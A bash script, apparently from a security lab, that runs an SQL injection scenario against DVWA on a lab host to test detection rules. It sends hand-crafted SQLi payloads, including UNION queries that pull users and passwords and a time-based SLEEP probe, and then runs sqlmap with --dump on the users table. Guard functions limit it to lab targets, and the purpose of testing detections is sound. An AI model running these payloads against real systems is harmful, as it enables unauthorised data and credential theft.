#!/usr/bin/env bash
# Scenario 02 - SQL injection against DVWA on web01.
# ATT&CK: T1190 (Exploit Public-Facing Application). Should fire MS-003 (SQLi
# syntax in the URL) and MS-002 (sqlmap User-Agent).
HERE="$(cd "$(dirname "$0")" && pwd)"; . "$HERE/_lab_guard.sh"
assert_on_kali
TARGET="${1:-$WEB01}"; require_lab_target "$TARGET"
BASE="http://$TARGET/dvwa"

banner "Logging into DVWA and setting security to low"
J=$(mktemp)
TOKEN=$(curl -s -c "$J" "$BASE/login.php" | grep -oP "user_token' value='\K[0-9a-f]+")
curl -s -b "$J" -c "$J" -o /dev/null \
  --data "username=admin&password=password&Login=Login&user_token=$TOKEN" "$BASE/login.php"
curl -s -b "$J" -c "$J" -o /dev/null "$BASE/security.php" \
  --data "security=low&seclev_submit=Submit&user_token=$(curl -s -b "$J" "$BASE/security.php" | grep -oP "user_token' value='\K[0-9a-f]+")"

banner "Hand-crafted injections (immediate MS-003 hits in access.log)"
for p in "1' OR '1'='1" "1 OR 1=1" "1' UNION SELECT user,password FROM users-- -" \
         "1' AND SLEEP(3)-- -" "1' AND '1'='1' UNION SELECT null,table_name FROM information_schema.tables-- -"; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p")
  curl -s -b "$J" -o /dev/null "$BASE/vulnerabilities/sqli/?id=$enc&Submit=Submit"
  echo "  sent: $p"
done

banner "sqlmap (automated; also triggers MS-002 via its User-Agent)"
DVWA_COOKIE=$(grep -oP 'PHPSESSID\s+\K\S+' "$J" | tail -1)
sqlmap -u "$BASE/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=$DVWA_COOKIE; security=low" \
  --batch --flush-session --level=2 --risk=2 --technique=BU --threads=4 \
  --dump -T users -D dvwa 2>/dev/null | grep -iE 'parameter|injectable|password|admin' | head -20 || true
rm -f "$J"
banner "done - check MS-003 / MS-002"
